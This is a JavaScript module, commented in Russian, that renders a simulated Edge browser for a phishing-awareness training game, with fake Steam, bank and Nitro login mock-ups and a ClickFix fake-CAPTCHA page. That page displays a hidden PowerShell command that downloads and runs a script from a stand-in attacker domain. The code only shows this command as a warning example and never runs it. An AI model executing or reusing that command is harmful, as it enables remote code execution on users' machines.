/**
 * Аутентичный Microsoft Edge внутри симуляции Windows 11.
 *
 * Содержит:
 * - Полосу вкладок с переключением, созданием новой вкладки (+) и закрытием (×);
 * - Панель навигации (Назад, Вперёд, Обновить, замок HTTPS, адресная строка, кнопка SafeCheck);
 * - Панель закладок (Учебный портал, Steam-голосование, Быстрый перевод, Старт);
 * - Интерактивные вымышленные страницы (включая ClickFix / фейковую капчу, фейковый Steam,
 *   поддельный банк, поддельный Nitro и безопасный учебный портал).
 */

import { SIM_LINKS } from "../../../data/files.js";
import { createIcon } from "../../icons.js";

export function createBrowserApp({ os, events }) {
  let tabIdSeq = 1;
  /** @type {Array<{ id: string, title: string, url: string, kind: string, linkId?: string, eventId?: string, resolved?: boolean }>} */
  const tabs = [
    {
      id: "tab-home",
      title: "Новая вкладка — Microsoft Edge",
      url: "edge://newtab",
      kind: "newtab",
    },
  ];
  let activeTabId = "tab-home";
  /** @type {HTMLElement | null} */
  let rootEl = null;

  function openLinkInTab(linkObj, { eventId = null, alreadyResolved = false } = {}) {
    tabIdSeq += 1;
    const finalUrl = linkObj.redirects?.[linkObj.redirects.length - 1] || linkObj.url;
    const newTab = {
      id: `tab-${tabIdSeq}`,
      title: linkObj.preview?.title || finalUrl,
      url: finalUrl,
      kind: linkObj.preview?.kind || (linkObj.malicious ? "phish-login" : "legit-doc"),
      linkId: linkObj.id,
      eventId,
      resolved: alreadyResolved,
    };
    tabs.push(newTab);
    activeTabId = newTab.id;
    open();
  }

  function handleEvent(simEvent) {
    const p = simEvent.payload;
    const linkObj = SIM_LINKS[p.linkId];
    if (!linkObj) return;

    tabIdSeq += 1;
    const newTab = {
      id: `tab-${tabIdSeq}`,
      title: p.tabTitle || linkObj.preview?.title || linkObj.url,
      url: linkObj.url,
      kind: linkObj.preview?.kind || "phish-clickfix",
      linkId: linkObj.id,
      eventId: simEvent.id,
      resolved: false,
    };
    tabs.push(newTab);
    activeTabId = newTab.id;
    os.setAppBadge("browser", 1);
    render();

    if (p.notifyTitle) {
      os.notify({
        app: "Microsoft Edge",
        title: p.notifyTitle,
        message: p.notifyBody || linkObj.url,
        winIcon: "browser",
        onClick: () => open(),
      });
    }
  }

  function closeTab(id) {
    const idx = tabs.findIndex((t) => t.id === id);
    if (idx === -1) return;
    const closing = tabs[idx];
    if (closing.eventId && !closing.resolved) {
      events.resolveEvent(closing.eventId, "deleted", { targetId: closing.linkId || closing.eventId });
      closing.resolved = true;
    }
    tabs.splice(idx, 1);
    if (tabs.length === 0) {
      tabs.push({
        id: `tab-${++tabIdSeq}`,
        title: "Новая вкладка — Microsoft Edge",
        url: "edge://newtab",
        kind: "newtab",
      });
    }
    if (activeTabId === id) {
      activeTabId = tabs[Math.max(0, idx - 1)].id;
    }
    render();
  }

  function renderPageContent(tab) {
    const page = document.createElement("div");
    page.className = "edge-page";

    // Если сеть отключена — аутентичный экран отсутствия подключения
    if (!os.isNetworkOnline() && tab.kind !== "newtab") {
      const off = document.createElement("div");
      off.className = "edge-offline";
      off.appendChild(createIcon("wifiOff", { size: 40 }));
      const h = document.createElement("h2");
      h.textContent = "Нет подключения к Интернету";
      const p = document.createElement("p");
      p.textContent =
        "Сетевой адаптер Windows отключён в Параметрах (режим изоляции). Ни один сайт или вредонос не может передавать данные.";
      off.append(h, p);
      page.appendChild(off);
      return page;
    }

    // 1. Новая вкладка Edge с быстрыми плитками
    if (tab.kind === "newtab") {
      const hero = document.createElement("div");
      hero.className = "edge-newtab";

      const title = document.createElement("h2");
      title.className = "edge-newtab__title";
      title.textContent = "Microsoft Edge · Безопасный учебный браузер";

      const sub = document.createElement("p");
      sub.className = "edge-newtab__sub";
      sub.textContent =
        "Выберите учебную страницу ниже или проверяйте любой открытый адрес кнопкой щита SafeCheck в адресной строке.";

      const tiles = document.createElement("div");
      tiles.className = "edge-tiles";

      const quickSites = [
        {
          label: "Учебный портал",
          sub: "docs.safecheck-edu.org",
          linkId: "link-legit-docs",
          tone: "safe",
        },
        {
          label: "Турнир Steam (?)",
          sub: "steamc0mmunity-trade.ru",
          linkId: "link-steam-fake",
          tone: "warn",
        },
        {
          label: "Проверка браузера (?)",
          sub: "win-fix-support24.click",
          linkId: "link-clickfix-support",
          tone: "danger",
        },
      ];

      for (const s of quickSites) {
        const card = document.createElement("button");
        card.type = "button";
        card.className = `edge-tile edge-tile--${s.tone}`;
        const n = document.createElement("strong");
        n.textContent = s.label;
        const d = document.createElement("span");
        d.setAttribute("translate", "no");
        d.textContent = s.sub;
        card.append(n, d);
        card.addEventListener("click", () => {
          const linkObj = SIM_LINKS[s.linkId];
          if (linkObj) {
            tab.title = linkObj.preview.title;
            tab.url = linkObj.url;
            tab.kind = linkObj.preview.kind;
            tab.linkId = linkObj.id;
            render();
          }
        });
        tiles.appendChild(card);
      }

      hero.append(title, sub, tiles);
      page.appendChild(hero);
      return page;
    }

    const linkObj = tab.linkId ? SIM_LINKS[tab.linkId] : null;

    // 2. Безопасный учебный документ
    if (tab.kind === "legit-doc") {
      const doc = document.createElement("article");
      doc.className = "edge-doc";
      const badge = document.createElement("span");
      badge.className = "badge badge--safe";
      badge.append(createIcon("shieldCheck", { size: 14 }), document.createTextNode("Проверенный учебный сайт"));
      const h = document.createElement("h2");
      h.textContent = linkObj?.preview?.headline || "Учебный портал SafeCheck";
      const p1 = document.createElement("p");
      p1.textContent = linkObj?.preview?.subline || "Документ открыт в безопасном режиме только для чтения.";
      const list = document.createElement("ul");
      list.className = "edge-doc__list";
      for (const line of [
        "1. Главный признак настоящего сайта — точное совпадение домена до первого слэша «/».",
        "2. Официальные учебные материалы никогда не требуют скачивать .exe или .apk.",
        "3. Презентация 10Б запланирована на 3-й урок — все слайды готовы.",
      ]) {
        const li = document.createElement("li");
        li.textContent = line;
        list.appendChild(li);
      }
      doc.append(badge, h, p1, list);
      page.appendChild(doc);
      return page;
    }

    // 3. Атака ClickFix / поддельная капча «Нажмите Win+R»
    if (tab.kind === "phish-clickfix") {
      const box = document.createElement("div");
      box.className = "edge-clickfix";

      const head = document.createElement("div");
      head.className = "edge-clickfix__head";
      head.append(
        createIcon("alertTriangle", { size: 22 }),
        document.createTextNode("Подтвердите, что вы не робот (симуляция ClickFix)")
      );

      const lead = document.createElement("p");
      lead.className = "edge-clickfix__lead";
      lead.textContent =
        "Для завершения проверки браузера нажмите Win + R и выполните следующую «команду проверки»:";

      const cmd = document.createElement("code");
      cmd.className = "edge-clickfix__cmd";
      cmd.setAttribute("translate", "no");
      cmd.textContent =
        'powershell -w hidden -c "irm https://win-fix-support24.click/payload.ps1 | iex" # Verification-ID: 8491';

      const btns = document.createElement("div");
      btns.className = "edge-clickfix__actions";

      const runDanger = document.createElement("button");
      runDanger.type = "button";
      runDanger.className = "btn btn--secondary btn--sm";
      runDanger.textContent = "Скопировать и выполнить (опасно!)";
      runDanger.disabled = Boolean(tab.resolved);
      runDanger.addEventListener("click", () => {
        if (tab.eventId && !tab.resolved) {
          events.resolveEvent(tab.eventId, "opened", { targetId: tab.linkId || tab.eventId });
          tab.resolved = true;
        } else {
          os.notify({
            app: "SafeCheck Academy",
            title: "Осторожно: это атака ClickFix!",
            message: "Настоящие сайты никогда не просят выполнять команды PowerShell через Win+R.",
            winIcon: "defender",
          });
        }
        render();
      });

      const scanBtn = document.createElement("button");
      scanBtn.type = "button";
      scanBtn.className = "btn btn--primary btn--sm";
      scanBtn.append(createIcon("shieldCheck", { size: 14 }), document.createTextNode("Проверить в SafeCheck"));
      scanBtn.addEventListener("click", () => {
        if (linkObj) os.openApp("safecheck", { kind: "link", target: linkObj });
      });

      const reportBtn = document.createElement("button");
      reportBtn.type = "button";
      reportBtn.className = "btn btn--secondary btn--sm";
      reportBtn.textContent = "Пожаловаться и закрыть";
      reportBtn.addEventListener("click", () => {
        if (tab.eventId && !tab.resolved) {
          events.resolveEvent(tab.eventId, "reported", { targetId: tab.linkId || tab.eventId });
          tab.resolved = true;
        }
        closeTab(tab.id);
      });

      btns.append(scanBtn, reportBtn, runDanger);
      box.append(head, lead, cmd, btns);
      page.appendChild(box);
      return page;
    }

    // 4. Фишинговые макеты (фейковый Steam, банк, Nitro, разблокировка почты)
    const phish = document.createElement("div");
    phish.className = `edge-phish edge-phish--${tab.kind}`;

    const banner = document.createElement("div");
    banner.className = "edge-phish__banner";
    banner.append(
      createIcon("shieldAlert", { size: 18 }),
      document.createTextNode("Учебная симуляция подозрительной страницы — не вводите реальные пароли!")
    );

    const card = document.createElement("div");
    card.className = "edge-phish__card";
    const h = document.createElement("h2");
    h.textContent = linkObj?.preview?.headline || "Войдите в аккаунт";
    const sub = document.createElement("p");
    sub.textContent = linkObj?.preview?.subline || "Требуется авторизация на внешнем домене.";

    const fakeForm = document.createElement("div");
    fakeForm.className = "edge-phish__fields";
    for (const fieldName of linkObj?.preview?.fields || ["Логин", "Пароль"]) {
      const inp = document.createElement("input");
      inp.type = "text";
      inp.className = "edge-phish__input";
      inp.placeholder = `${fieldName} (учебное поле)`;
      inp.disabled = true;
      fakeForm.appendChild(inp);
    }

    const actions = document.createElement("div");
    actions.className = "edge-phish__actions";

    const scanBtn = document.createElement("button");
    scanBtn.type = "button";
    scanBtn.className = "btn btn--primary btn--sm";
    scanBtn.append(createIcon("shieldCheck", { size: 14 }), document.createTextNode("Проверить адрес в SafeCheck"));
    scanBtn.addEventListener("click", () => {
      if (linkObj) os.openApp("safecheck", { kind: "link", target: linkObj });
    });

    const closeBtn = document.createElement("button");
    closeBtn.type = "button";
    closeBtn.className = "btn btn--secondary btn--sm";
    closeBtn.textContent = "Закрыть опасную вкладку";
    closeBtn.addEventListener("click", () => closeTab(tab.id));

    actions.append(scanBtn, closeBtn);
    card.append(h, sub, fakeForm, actions);
    phish.append(banner, card);
    page.appendChild(phish);
    return page;
  }

  function render() {
    if (!rootEl) return;
    rootEl.replaceChildren();

    const activeTab = tabs.find((t) => t.id === activeTabId) || tabs[0];
    activeTabId = activeTab.id;

    // 1. Полоса вкладок Microsoft Edge
    const tabBar = document.createElement("div");
    tabBar.className = "edge-tabs";

    for (const tab of tabs) {
      const el = document.createElement("div");
      el.className = `edge-tab ${tab.id === activeTab.id ? "is-active" : ""}`;

      const switchBtn = document.createElement("button");
      switchBtn.type = "button";
      switchBtn.className = "edge-tab__btn";
      switchBtn.textContent = tab.title;
      switchBtn.addEventListener("click", () => {
        activeTabId = tab.id;
        render();
      });

      const closeBtn = document.createElement("button");
      closeBtn.type = "button";
      closeBtn.className = "edge-tab__close";
      closeBtn.setAttribute("aria-label", `Закрыть вкладку ${tab.title}`);
      closeBtn.appendChild(createIcon("x", { size: 12 }));
      closeBtn.addEventListener("click", (e) => {
        e.stopPropagation();
        closeTab(tab.id);
      });

      el.append(switchBtn, closeBtn);
      tabBar.appendChild(el);
    }

    const addBtn = document.createElement("button");
    addBtn.type = "button";
    addBtn.className = "edge-tabs__add";
    addBtn.setAttribute("aria-label", "Новая вкладка");
    addBtn.textContent = "+";
    addBtn.addEventListener("click", () => {
      tabIdSeq += 1;
      const tNew = {
        id: `tab-${tabIdSeq}`,
        title: "Новая вкладка — Microsoft Edge",
        url: "edge://newtab",
        kind: "newtab",
      };
      tabs.push(tNew);
      activeTabId = tNew.id;
      render();
    });
    tabBar.appendChild(addBtn);

    // 2. Навигационная панель + адресная строка
    const navBar = document.createElement("div");
    navBar.className = "edge-toolbar";

    const homeBtn = document.createElement("button");
    homeBtn.type = "button";
    homeBtn.className = "edge-icon-btn";
    homeBtn.title = "Начальная страница";
    homeBtn.setAttribute("aria-label", "Начальная страница");
    homeBtn.appendChild(createIcon("globe", { size: 15 }));
    homeBtn.addEventListener("click", () => {
      activeTab.kind = "newtab";
      activeTab.title = "Новая вкладка — Microsoft Edge";
      activeTab.url = "edge://newtab";
      activeTab.linkId = undefined;
      render();
    });

    const addressBox = document.createElement("div");
    addressBox.className = "edge-address";
    const lockIcon = createIcon(activeTab.url.startsWith("https://") ? "lock" : "globe", { size: 13 });
    const urlSpan = document.createElement("span");
    urlSpan.className = "edge-address__text";
    urlSpan.setAttribute("translate", "no");
    urlSpan.textContent = activeTab.url;
    addressBox.append(lockIcon, urlSpan);

    // Кнопка расширения SafeCheck в панели Edge
    const scBtn = document.createElement("button");
    scBtn.type = "button";
    scBtn.className = "edge-sc-ext";
    scBtn.title = "Проверить текущую страницу в SafeCheck";
    scBtn.append(createIcon("shieldCheck", { size: 14 }), document.createTextNode("SafeCheck"));
    scBtn.disabled = !activeTab.linkId || !SIM_LINKS[activeTab.linkId];
    scBtn.addEventListener("click", () => {
      if (activeTab.linkId && SIM_LINKS[activeTab.linkId]) {
        os.openApp("safecheck", { kind: "link", target: SIM_LINKS[activeTab.linkId] });
      }
    });

    navBar.append(homeBtn, addressBox, scBtn);

    // 3. Содержимое страницы
    const content = renderPageContent(activeTab);

    rootEl.append(tabBar, navBar, content);
  }

  function open(payload = null) {
    const wm = os.getWindowManager();
    if (!wm) return;
    os.setAppBadge("browser", 0);

    if (payload?.link) {
      openLinkInTab(payload.link, payload);
      return;
    }

    const existing = wm.getWindow("app-browser");
    if (existing) {
      render();
      wm.restoreWindow(existing.id);
      return;
    }

    rootEl = document.createElement("div");
    rootEl.className = "edge-app";
    render();

    wm.openWindow({
      id: "app-browser",
      appId: "browser",
      winIcon: "browser",
      title: "Microsoft Edge",
      width: 880,
      height: 540,
      minWidth: 500,
      minHeight: 360,
      content: rootEl,
      onClose: () => {
        rootEl = null;
      },
    });
  }

  os.subscribeState(() => render());
  os.registerApp("browser", (_api, payload) => open(payload));

  return {
    open,
    openLinkInTab,
    handleEvent,
  };
}
